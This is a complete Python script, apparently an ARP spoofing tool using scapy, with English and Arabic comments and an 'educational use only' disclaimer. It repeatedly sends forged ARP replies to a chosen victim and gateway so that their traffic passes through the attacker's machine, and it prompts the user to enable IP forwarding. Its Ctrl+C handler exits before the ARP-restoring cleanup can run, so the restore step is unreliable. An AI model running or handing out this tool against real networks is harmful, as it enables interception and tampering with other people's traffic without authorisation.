#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ARP Spoofer Tool
================
A professional ARP Spoofing tool for educational and ethical penetration testing purposes.

⚠️  DISCLAIMER: For educational/authorized testing purposes only.
⚠️  تنبيه: للاستخدام التعليمي أو على شبكات تملك إذناً كتابياً بها فقط.
"""

import argparse
import sys
import time
import signal
from scapy.all import ARP, Ether, srp, send, get_if_hwaddr, conf
import logging

# ============================================================
# Logging Configuration / إعدادات السجلات
# ============================================================
logging.basicConfig(
    level=logging.INFO,
    format="[%(asctime)s] [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger(__name__)


# ============================================================
# Banner / البانر
# ============================================================
BANNER = r"""
    ___    ____  ____     _____                     __          
   /   |  / __ \/ __ \   / ___/____  ____  ____  / /____  _____
  / /| | / /_/ / /_/ /   \__ \/ __ \/ __ \/ __ \/ __/ _ \/ ___/
 / ___ |/ _, _/ ____/   ___/ / /_/ / /_/ / /_/ / /_/  __/ /    
/_/  |_/_/ |_/_/       /____/ .___/\____/\____/\__/\___/_/     
                           /_/                                  
        ARP Spoofing Tool - Educational Use Only
"""


# ============================================================
# Argument Parser / معالج المدخلات
# ============================================================
def get_arguments():
    """
    Parse command-line arguments.
    تحليل مدخلات سطر الأوامر.
    """
    parser = argparse.ArgumentParser(
        description="ARP Spoofing Tool (Educational Use Only)",
        epilog="Example: sudo python3 arp_spoofer.py -t 192.168.1.10 -r 192.168.1.1 -i eth0",
    )
    parser.add_argument("-t", "--target", dest="target_ip", required=True,
                        help="Victim IP address")
    parser.add_argument("-r", "--router", dest="gateway_ip", required=True,
                        help="Gateway/Router IP address")
    parser.add_argument("-i", "--interface", dest="interface", default=None,
                        help="Network interface (e.g., eth0, wlan0)")
    parser.add_argument("-d", "--delay", dest="delay", type=float, default=2.0,
                        help="Delay between packets in seconds (default: 2)")
    return parser.parse_args()


# ============================================================
# MAC Address Resolver / محلل عنوان MAC
# ============================================================
def get_mac(ip, retries=3):
    """
    Get the MAC address of a given IP using ARP request.
    الحصول على عنوان MAC لعنوان IP معين باستخدام طلب ARP.

    :param ip: Target IP address
    :param retries: Number of retry attempts
    :return: MAC address string or None
    """
    for attempt in range(retries):
        arp_request = ARP(pdst=ip)
        broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
        packet = broadcast / arp_request
        answered = srp(packet, timeout=1, verbose=False)[0]
        if answered:
            return answered[0][1].hwsrc
        log.warning(f"Attempt {attempt + 1}/{retries} - No response from {ip}")
    return None


# ============================================================
# ARP Spoofing / تسميم ARP
# ============================================================
def spoof(target_ip, spoof_ip, target_mac, attacker_mac):
    """
    Send a spoofed ARP response to the target.
    إرسال رد ARP مزيف للهدف.
    """
    # op=2 means ARP Reply / op=2 تعني رد ARP
    # hwsrc = attacker's MAC (fixes the scapy warning)
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip, hwsrc=attacker_mac)
    send(packet, verbose=False)


# ============================================================
# Restore ARP Tables / استعادة جداول ARP
# ============================================================
def restore(destination_ip, source_ip, destination_mac, source_mac):
    """
    Restore the original ARP table by sending correct ARP replies.
    استعادة جدول ARP الأصلي بإرسال ردود ARP صحيحة.
    """
    packet = ARP(
        op=2,
        pdst=destination_ip,
        hwdst=destination_mac,
        psrc=source_ip,
        hwsrc=source_mac,
    )
    send(packet, verbose=False, count=5)


# ============================================================
# Signal Handler / معالج الإشارات
# ============================================================
def signal_handler(sig, frame):
    """Handle Ctrl+C gracefully / التعامل مع Ctrl+C بسلاسة."""
    log.info("Interrupt received. Cleaning up...")
    sys.exit(0)


# ============================================================
# Main / الدالة الرئيسية
# ============================================================
def main():
    print(BANNER)
    args = get_arguments()

    target_ip = args.target_ip
    gateway_ip = args.gateway_ip
    delay = args.delay

    # Set interface if provided / تعيين الواجهة إن وُجدت
    if args.interface:
        conf.iface = args.interface
        log.info(f"Using interface: {args.interface}")

    # Get attacker MAC address / الحصول على عنوان MAC الخاص بالمهاجم
    try:
        attacker_mac = get_if_hwaddr(conf.iface)
        log.info(f"Attacker MAC: {attacker_mac}")
    except Exception as e:
        log.error(f"Failed to get attacker MAC address: {e}")
        sys.exit(1)

    # Resolve MAC addresses / استخراج عناوين MAC
    log.info(f"Resolving MAC for target: {target_ip}")
    target_mac = get_mac(target_ip)
    if not target_mac:
        log.error(f"Could not resolve MAC for target {target_ip}. Exiting.")
        sys.exit(1)

    log.info(f"Resolving MAC for gateway: {gateway_ip}")
    gateway_mac = get_mac(gateway_ip)
    if not gateway_mac:
        log.error(f"Could not resolve MAC for gateway {gateway_ip}. Exiting.")
        sys.exit(1)

    log.info(f"Target MAC  : {target_mac}")
    log.info(f"Gateway MAC : {gateway_mac}")

    # Enable IP forwarding reminder / تذكير بتفعيل IP forwarding
    log.warning("Ensure IP forwarding is enabled: echo 1 > /proc/sys/net/ipv4/ip_forward")

    # Register signal handler / تسجيل معالج الإشارة
    signal.signal(signal.SIGINT, signal_handler)

    sent_packets = 0
    try:
        while True:
            spoof(target_ip, gateway_ip, target_mac, attacker_mac)
            spoof(gateway_ip, target_ip, gateway_mac, attacker_mac)
            sent_packets += 2
            log.info(f"[+] Packets sent: {sent_packets} | Target: {target_ip} <-> Gateway: {gateway_ip}")
            time.sleep(delay)
    except KeyboardInterrupt:
        log.info("Restoring ARP tables...")
        restore(target_ip, gateway_ip, target_mac, gateway_mac)
        restore(gateway_ip, target_ip, gateway_mac, target_mac)
        log.info("ARP tables restored. Exiting.")
    except Exception as e:
        log.error(f"Unexpected error: {e}")
        restore(target_ip, gateway_ip, target_mac, gateway_mac)
        restore(gateway_ip, target_ip, gateway_mac, target_mac)
        sys.exit(1)


if __name__ == "__main__":
    main()
